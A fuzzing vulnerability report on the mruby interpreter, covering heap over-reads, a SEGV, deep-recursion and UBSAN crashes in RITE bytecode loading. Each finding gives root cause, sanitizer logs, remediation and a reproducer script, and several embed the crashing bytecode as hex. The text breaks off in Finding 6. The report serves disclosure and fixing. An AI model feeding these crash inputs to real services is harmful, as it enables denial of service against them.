# mruby

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-476
**Upstream report**: [#7032](https://github.com/mruby/mruby/issues/7032)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: Heap buffer over-read during RITE bytecode execution (OP_LOADSYM @ vm.c:2437)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: AddressSanitizer
- **Location**: `src/vm.c:2437 (mrb_vm_exec)`

**Root cause.** A malicious RITE0400 bytecode is dispatched by mrb_load_detect_file_cxt to mrb_load_irep_buf_cxt. During deserialization irep_alloc_consolidated (load.c:140) allocates an 80-byte consolidated block (tiny syms array) based on input fields, then mrb_vm_exec executes the OP_LOADSYM instruction which indexes irep->syms[b] directly with the attacker-controlled operand b, with no b<slen bounds check, causing a read 992 bytes past the region (READ of size 4).

**Impact.** Any .mrb bytecode can crash the mruby process reliably (DoS). The attacker fully controls the input, so any service that loads untrusted bytecode (embedded, CI, parsing services) can be remotely denial-of-serviced. The over-read can also leak adjacent heap data into program logic (info leak) or lead to subsequent uncontrolled behaviour.

**Remediation.** Add a validation pass over the deserialized irep, or bounds-check every instruction-operand index in the VM: b < irep->slen for OP_LOADSYM/OP_GETCONST, b < irep->plen for OP_LOADL, register operands < irep->nregs. Reject bytecode whose operands are out of range.

**Reproduction.**

- PoC file: `id:000112,sig:06,src:000012,time:152414,execs:299665,op:havoc,rep:2`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==1085684==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7be5d0ce0530 at pc 0x5650ea1ccb1a bp 0x7ffe63af5f30 sp 0x7ffe63af5f28
READ of size 4 at 0x7be5d0ce0530 thread T0
    #0 0x5650ea1ccb19 in mrb_vm_exec /src/src/vm.c:2437:7
    #1 0x5650e9f24653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
    #2 0x5650e9e6699b in LLVMFuzzerTestOneInput /src/oss-fuzz/mruby_load_detect_file_fuzzer.c:75:3
    #3 0x5650ea27ca19 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #4 0x5650ea27c819 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #5 0x5650ea27c3bb in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
0x7be5d0ce0530 is located 992 bytes after 80-byte region [0x7be5d0ce0100,0x7be5d0ce0150)
allocated by thread T0 here:
    #0 0x5650e9e242dc in realloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:81:3
    #1 0x5650e9e692a4 in mrb_realloc_simple /src/src/gc.c:280:8
    #2 0x5650e9e6a2e8 in mrb_realloc /src/src/gc.c:344:8
    #3 0x5650e9e6a2e8 in mrb_malloc /src/src/gc.c:354:10
    #4 0x5650e9e6a2e8 in mrb_calloc /src/src/gc.c:373:9
    #5 0x5650ea1db06f in irep_alloc_consolidated /src/src/load.c:140:21
    #6 0x5650ea1db06f in read_irep_record_1 /src/src/load.c:197:12
    #7 0x5650ea1db06f in read_irep_record /src/src/load.c:355:26
    #8 0x5650ea1d7206 in read_section_irep /src/src/load.c:395:7
    #9 0x5650ea1d7206 in read_irep /src/src/load.c:713:14
    #10 0x5650ea1d610f in mrb_proc_read_irep_buf /src/src/load.c:756:10
    #11 0x5650ea1d610f in mrb_load_irep_buf_cxt /src/src/load.c:795:25
    #12 0x5650e9f24653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/src/vm.c:2437:7 in mrb_vm_exec
==1085684==ABORTING
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545aff303030495245500000002c303430300000001c0002000200000000000000041000fa75000000020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 2: SEGV during RITE bytecode execution (mrb_vm_exec @ vm.c:3936, read on unknown address)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/vm.c:3936 (mrb_vm_exec)`

**Root cause.** In the same RITE-bytecode execution chain (mrb_load_detect_file_cxt->mrb_load_irep_buf_cxt->mrb_vm_exec), the VM performs a READ on the unknown address 0x7cc1b5e56888 at vm.c:3936. The address is derived from attacker-controlled instructions/operands without validation by either the deserializer or the VM, causing SIGSEGV (READ memory access).

**Impact.** Process crash DoS. The input is fully controlled and reliably triggers SIGSEGV. Same family as VUL-1 (VM executes untrusted bytecode without bounds checks) but is an independent crash vector for untrusted .mrb loading.

**Remediation.** Same as VUL-1: validate instruction operands of the deserialized irep; every array index (regs/pool/syms/reps) and jump target in the VM must be within legal bounds, otherwise raise an exception and refuse execution.

**Reproduction.**

- PoC file: `id:000114,sig:06,src:000012,time:152449,execs:299709,op:havoc,rep:2`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1085711==ERROR: AddressSanitizer: SEGV on unknown address 0x7cc1b5e56888 (pc 0x55fccef8fd9a bp 0x7ffce5d24c70 sp 0x7ffce5d23f20 T0)
==1085711==The signal is caused by a READ memory access.
    #0 0x55fccef8fd9a in mrb_vm_exec /src/src/vm.c:3936:14
    #1 0x55fcced5b653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
    #2 0x55fccec9d99b in LLVMFuzzerTestOneInput /src/oss-fuzz/mruby_load_detect_file_fuzzer.c:75:3
    #3 0x55fccf0b3a19 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #4 0x55fccf0b3819 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #5 0x55fccf0b33bb in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
==1085711==Register values:
rax = 0x00000f9836bcad11  rbx = 0x000055fccf161728  rcx = 0x000055fccfb50670  rdx = 0x0000000000000001
rdi = 0x00007cc1b5e56888  rsi = 0x0000000000000001  rbp = 0x00007ffce5d24c70  rsp = 0x00007ffce5d23f20
 r8 = 0x0000000000015be6   r9 = 0x000055fccf1b1aec  r10 = 0x0000000000000001  r11 = 0x0000000000000001
r12 = 0x000055fccf161728  r13 = 0x00007ce1b5de0080  r14 = 0x000055fccf1aac84  r15 = 0x000055fccf1aac84
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /src/src/vm.c:3936:14 in mrb_vm_exec
==1085711==ABORTING
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545a30303030495245500000002c303430300000001ced01000e000000000000000410000176000000020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 3: iseq over-read during RITE bytecode execution (mrb_vm_exec @ vm.c:3718)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: AddressSanitizer
- **Location**: `src/vm.c:3718 (mrb_vm_exec)`

**Root cause.** read_irep_record_1 (load.c:216) allocates a 4-byte iseq array (mrb_code*) from the input ilen, but the VM reads 1 byte past it at vm.c:3718 (exactly at the end of the 4-byte region). Root cause: the ilen field disagrees with the number of bytes needed to decode the instructions, and the VM's per-instruction fetch has no remaining-instruction bound check.

**Impact.** Process crash DoS (READ of size 1, exactly 1 byte past the region). The attacker-controlled ilen and iseq contents determine the over-read position and reliably reproduce the crash; the off-by-one may also pull an adjacent heap byte into instruction decode.

**Remediation.** During deserialization, verify the iseq has enough bytes to hold all instructions; in the VM execution loop, track remaining iseq bytes and raise an exception on overrun.

**Reproduction.**

- PoC file: `id:000118,sig:06,src:000012,time:152627,execs:299904,op:havoc,rep:1`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==1085764==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7b45b9ce0e74 at pc 0x55c60bb70c4d bp 0x7ffd0a84cb90 sp 0x7ffd0a84cb88
READ of size 1 at 0x7b45b9ce0e74 thread T0
    #0 0x55c60bb70c4c in mrb_vm_exec /src/src/vm.c:3718:5
    #1 0x55c60b8c3653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
    #2 0x55c60b80599b in LLVMFuzzerTestOneInput /src/oss-fuzz/mruby_load_detect_file_fuzzer.c:75:3
    #3 0x55c60bc1ba19 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #4 0x55c60bc1b819 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
0x7b45b9ce0e74 is located 0 bytes after 4-byte region [0x7b45b9ce0e70,0x7b45b9ce0e74)
allocated by thread T0 here:
    #0 0x55c60b7c32dc in realloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:81:3
    #1 0x55c60b8082a4 in mrb_realloc_simple /src/src/gc.c:280:8
    #2 0x55c60b809117 in mrb_realloc /src/src/gc.c:344:8
    #3 0x55c60b809117 in mrb_malloc /src/src/gc.c:354:10
    #4 0x55c60bb787c3 in read_irep_record_1 /src/src/load.c:216:19
    #5 0x55c60bb787c3 in read_irep_record /src/src/load.c:355:26
    #6 0x55c60bb76206 in read_section_irep /src/src/load.c:395:7
    #7 0x55c60bb76206 in read_irep /src/src/load.c:713:14
    #8 0x55c60bb7510f in mrb_proc_read_irep_buf /src/src/load.c:756:10
    #9 0x55c60bb7510f in mrb_load_irep_buf_cxt /src/src/load.c:795:25
    #10 0x55c60b8c3653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/src/vm.c:3718:5 in mrb_vm_exec
==1085764==ABORTING
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545a30303030495245500000002c303430300000001c00020002000000000000000410000164000000020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 4: iseq over-read during RITE bytecode execution (mrb_vm_exec @ vm.c:2356)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: AddressSanitizer
- **Location**: `src/vm.c:2356 (mrb_vm_exec)`

**Root cause.** Same root-cause family as VUL-3: the 4-byte iseq region allocated by read_irep_record_1 (load.c:216) is over-read by 1 byte at vm.c:2356. That location decodes instructions such as OP_MOVE, showing ilen disagrees with the real iseq length and the VM fetches past the end of the buffer.

**Impact.** Process crash DoS (READ of size 1). Independent location from VUL-3 with the same 4-byte iseq allocation source; both stem from the VM lacking fetch-bounds validation on untrusted bytecode.

**Remediation.** Same as VUL-3: validate that ilen matches the decodable iseq length and track remaining bytes in the VM loop.

**Reproduction.**

- PoC file: `id:000119,sig:06,src:000012,time:152705,execs:299988,op:havoc,rep:2`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==1085778==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7b90a9ae0e74 at pc 0x55c6eebe0e7f bp 0x7fff3eda3450 sp 0x7fff3eda3448
READ of size 1 at 0x7b90a9ae0e74 thread T0
    #0 0x55c6eebe0e7e in mrb_vm_exec /src/src/vm.c:2356:5
    #1 0x55c6ee938653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
    #2 0x55c6ee87a99b in LLVMFuzzerTestOneInput /src/oss-fuzz/mruby_load_detect_file_fuzzer.c:75:3
    #3 0x55c6eec90a19 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
0x7b90a9ae0e74 is located 0 bytes after 4-byte region [0x7b90a9ae0e70,0x7b90a9ae0e74)
allocated by thread T0 here:
    #0 0x55c6ee8382dc in realloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:81:3
    #1 0x55c6ee87d2a4 in mrb_realloc_simple /src/src/gc.c:280:8
    #2 0x55c6ee87e117 in mrb_realloc /src/src/gc.c:344:8
    #3 0x55c6ee87e117 in mrb_malloc /src/src/gc.c:354:10
    #4 0x55c6eebed7c3 in read_irep_record_1 /src/src/load.c:216:19
    #5 0x55c6eebed7c3 in read_irep_record /src/src/load.c:355:26
    #6 0x55c6eebeb206 in read_section_irep /src/src/load.c:395:7
    #7 0x55c6eebeb206 in read_irep /src/src/load.c:713:14
    #8 0x55c6eebea10f in mrb_proc_read_irep_buf /src/src/load.c:756:10
    #9 0x55c6eebea10f in mrb_load_irep_buf_cxt /src/src/load.c:795:25
    #10 0x55c6ee938653 in mrb_load_detect_file_cxt /src/mrbgems/mruby-compiler/src/mruby_compat.c:518:14
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/src/vm.c:2356:5 in mrb_vm_exec
==1085778==ABORTING
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('5249544530343030000000404d41545a30303030495245500000002c303430300000001bf3020002000000000000000405000176000000020003666f6f00ffff'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

```

---

## Finding 5: Deep-recursion over-read in RITE bytecode deserialization (bin_to_uint16 @ dump.h:147)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/include/mruby/dump.h:147 (bin_to_uint16) <- src/load.c:324 (read_irep_record_1) <- src/load.c:370 (read_irep_record recursion)`

**Root cause.** read_irep_record (load.c:355/370) recurses on nested ireps (rlen) with no depth limit, and field reads (bin_to_uint16, dump.h:147) only check src>end at a few points. An attacker builds 41+ levels of rlen=1 nested ireps; recursion runs deeper and deeper until it crosses the input buffer boundary and performs a 1-byte read on an ASAN-poisoned region at load.c:324 (use-after-poison).

**Impact.** Process crash DoS; the deep recursion can also exhaust the C stack (this POC reaches 41+ levels). An attacker who controls a .mrb file can crash the deserializing process; this matches the static-analysis 'recursion with no depth limit' stack-overflow risk at load.c:352.

**Remediation.** Add a maximum recursion depth (e.g. 64) to read_irep_record and check src<=end before every bin_to_uint*/memcpy. Return FALSE and reject the bytecode on depth/overflow violation.

**Reproduction.**

- PoC file: `id:000015,sig:06,src:000180,time:88406,execs:109986,op:havoc,rep:3  (afl_crashes_v4_mruby_read_irep_fuzzer/; sha256=836b6262a2d617f51772190254d9dd2cafaae90718e3893bd5bc2c75e671f332)`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==1085857==ERROR: AddressSanitizer: use-after-poison on address 0x7b64a3dde250 at pc 0x55e3c4f33004 bp 0x7ffd85aff0f0 sp 0x7ffd85aff0e8
READ of size 1 at 0x7b64a3dde250 thread T0
    #0 0x55e3c4f33003 in bin_to_uint16 /src/include/mruby/dump.h:147:20
    #1 0x55e3c4f33003 in read_irep_record_1 /src/src/load.c:324:13
    #2 0x55e3c4f33003 in read_irep_record /src/src/load.c:355:26
    #3 0x55e3c4f324be in read_irep_record /src/src/load.c:370:19
    #4 0x55e3c4f324be in read_irep_record /src/src/load.c:370:19
    #5 0x55e3c4f324be in read_irep_record /src/src/load.c:370:19
    ... (read_irep_record @ load.c:370 recursion, 41+ levels in total)
    #44 0x55e3c4f324be in read_irep_record /src/src/load.c:370:19
    #45 0x55e3c4f2e026 in read_section_irep /src/src/load.c:395:7
SUMMARY: AddressSanitizer: use-after-poison /src/include/mruby/dump.h:147:20 in bin_to_uint16
==1085857==ABORTING
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
#   python3 -c "import binascii,sys; open('poc.bin','wb').write(binascii.unhexlify('POC_HEX'.replace(' ','')))"
#   ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./repro poc.bin
#   # expected exit codes are given per entry (134=SIGABRT ASAN / 132=SIGILL UBSAN trap).
#
# hint: the RITE bytecode path can also be reproduced with a sanitizer-built mruby main program:
#   build/host/bin/mruby -b poc.bin        # RITE bytecode (VUL-1/2/3/4/5/6/8/9/10)
#   build/host/bin/mruby poc.rb            # Ruby source (VUL-7)

# VUL-5 is triggered with mruby_read_irep_fuzzer (mrb_read_irep_buf, pure deserialization).
# the full POC file is large, rebuild it per its structure (rlen=1 recursively nested irep record) or use the original file verified by the report sha256.
```

---

## Finding 6: UBSAN undefined behaviour in RITE bytecode loading (read_irep @ load.c:392)

- **Severity**: medium
- **CWE**: CWE-758
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/load.c:392 (read_irep)`

**Root cause.** Malformed RITE section/record length fields make read_irep (load.c:392, called via mrb_proc_read_irep_buf) reach undefined behaviour that UBSAN detects; the compiler emits a trap instruction (SIGILL) under -fno-sanitize-recover=all. gdb disassembly confirms the trap inside read_irep at load.c:392.

**Impact.** The process terminates with SIGILL (DoS) when loading malformed bytecode. UBSAN-level undefined behaviour usually corresponds to pointer arithmetic/integer overflow which, without sanitizers, could become real memory corruption.

**Remediation.** Strictly validate section/record lengths and consistency in read_irep (section_size vs bin_size, record length vs remaining bytes) so pointers never cross the buffer before arithmetic/dereference.

**Reproduction.**

- PoC file: `id:000105,sig:04,src:000009,time:120079,execs:236208,op:havoc,rep:2`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
(gdb disassembly confirms the SIGILL trap)
Program received signal SIGILL, Illegal instruction.
0x0000555555a1f715 in read_irep (mrb=0x7eaff70e0200, bin=<optimized out>, bufsize=<optimized out>, flags=<optimized out>) at src/load.c:392
#0  0x0000555555a1f715 in read_irep (mrb=..., bin=..., bufsize=..., flags=...) at src/load.c:392
#1  0x0000555555a1d110 in mrb_proc_read_irep_buf (mrb=..., buf=0x1, bufsize=1, bufsize@entry=103) at src/load.c:756
#2  mrb_load_irep_buf_cxt (mrb=..., buf=0x1, bufsize=1, bufsize@entry=103, c=...) at src/load.c:795
replay exit=132 (SIGILL, UBSAN trap instruction)
```

**Reproducer command.**

```bash
# ================= standalone reproduction steps (any machine, no need for this server) =================
#
# prerequisite: clang/llvm + rake + ruby (needed to build mruby). Ubuntu/Debian:
#   apt-get install -y clang ruby rake
#
# 1) obtain the mruby 4.0.0 source and place this report harness into the oss-fuzz/ directory:
#   git clone https://github.com/mruby/mruby.git && cd mruby
#   # save this report's harness_context.harness_code as oss-fuzz/mruby_load_detect_file_fuzzer.c
#
# 2) build libmruby.a (with mruby-compiler/Prism and ASAN+UBSAN, equivalent to the vul image artifact):
#   rake MRUBY_CONFIG=build_config/oss-fuzz.rb build
#   # if that config is absent, you can run:
#   #   make MRUBY_CONFIG=... ; or compile src/*.c directly with clang -- the key is that you need
#   #   -fsanitize=address,undefined -fno-sanitize-recover=all with Prism enabled
#
# 3) compile the single-file reproducer (self-written main, replacing the libFuzzer/AFL driver):
#   cat > main.c <<'EOF'
#   #define _GNU_SOURCE
#   #include <stdio.h>
#   #include <mruby.h>
#   #include <mruby/compile.h>
#   int main(int argc, char **argv) {
#     FILE *fp = fopen(argv[1], "rb");
#     mrb_state *mrb = mrb_open();
#     mrb_ccontext *c = mrb_ccontext_new(mrb);
#     c->capture_errors = TRUE;
#     mrb_load_detect_file_cxt(mrb, fp, c);
#     mrb_ccontext_free(mrb, c);
#     fclose(fp); mrb_close(mrb);
#     return 0;
#   }
#   EOF
#   clang -g -O1 -fsanitize=address,undefined -fno-sanitize-recover=all \
#     -I. -Iinclude -Ibuild/host/include -Imrbgems/mruby-compiler/include \
#     -Imrbgems/mruby-compiler/lib/prism/include \
#     main.c build/host/lib/libmruby.a -lm -o repro
#
# 4) write this entry's trigger_paths poc_hex (spaces removed) back to poc.bin and run:
